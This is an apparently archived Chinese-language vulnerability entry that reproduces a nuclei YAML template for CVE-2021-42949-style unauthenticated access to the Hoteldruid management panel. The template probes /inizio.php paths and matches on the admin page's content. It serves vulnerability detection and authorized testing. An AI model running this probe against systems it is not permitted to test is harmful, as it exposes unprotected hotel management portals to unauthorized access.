---
title: 'unauth-hoteldruid-panel: Hoteldruid Management Panel Access'
cve: ''
severity: 高危
type: ''
vendor: digitaldruid
product: Hoteldruid
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/unauth-hoteldruid-panel.yaml
biupoc_url: https://poc.biu.life/ti/Dsy01LMlReOvllrYDapSkl-WLnH8pZZnzM04bUTsaKZzegGqROetBqKcqEA1sqeIc3HgQuyPeYLJ_LhZBgNp3l1qcJdW9Gy24Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/unauth-hoteldruid-panel.yaml
- https://s4e.io/tools/hoteldruid-unauthorized-admin-access
- https://cve.imfht.com/detail/CVE-2021-42949?lang=en
- https://github.com/projectdiscovery/nuclei-templates
- https://www.exploit-db.com/exploits/50754
- https://cve.imfht.com/poc_detail/ea9827662b97d97ffbe3761e580a609c5acc70ff?lang=en
- https://github.com/WadQamar10/Templates/blob/main/unauth-hoteldruid-panel.yaml
- https://www.hoteldruid.com/
---

# unauth-hoteldruid-panel: Hoteldruid Management Panel Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Dsy01LMlReOvllrYDapSkl-WLnH8pZZnzM04bUTsaKZzegGqROetBqKcqEA1sqeIc3HgQuyPeYLJ_LhZBgNp3l1qcJdW9Gy24Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hoteldruid
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in Hoteldruid Panel allows remote unauthenticated users access to the management portal without authentication.

## PoC

```yaml
id: unauth-hoteldruid-panel

info:
  name: Hoteldruid Management Panel Access
  author: princechaddha
  severity: high
  description: A vulnerability in Hoteldruid Panel allows remote unauthenticated users access to the management portal without authentication.
  reference:
    - https://github.com/nomi-sec/PoC-in-GitHub/blob/master/2021/CVE-2021-42949.json
    - https://www.hoteldruid.com/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: hoteldruid,panel,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/hoteldruid/inizio.php"
      - "{{BaseURL}}/inizio.php"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - "<title> HotelDruid </title>"
          - "<b>INSERT:</b>"
          - "<b>TABLES:</b>"
        condition: and
# digest: 4a0a00473045022100862b574e22609bb49ca82d516825659f472b1e443becbf234f214eca1cc6e1d602200ae4089e79ab728da678ee2cf02422562241b39a755f34f24530aeae3a959ce4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unauth-hoteldruid-panel-hoteldruid-management-panel-access.yaml`](../../pocs/2025/2025_unauth-hoteldruid-panel-hoteldruid-management-panel-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/unauth-hoteldruid-panel.yaml
- https://s4e.io/tools/hoteldruid-unauthorized-admin-access
- https://cve.imfht.com/detail/CVE-2021-42949?lang=en
- https://github.com/projectdiscovery/nuclei-templates
- https://www.exploit-db.com/exploits/50754
- https://cve.imfht.com/poc_detail/ea9827662b97d97ffbe3761e580a609c5acc70ff?lang=en
- https://github.com/WadQamar10/Templates/blob/main/unauth-hoteldruid-panel.yaml
- https://www.hoteldruid.com/
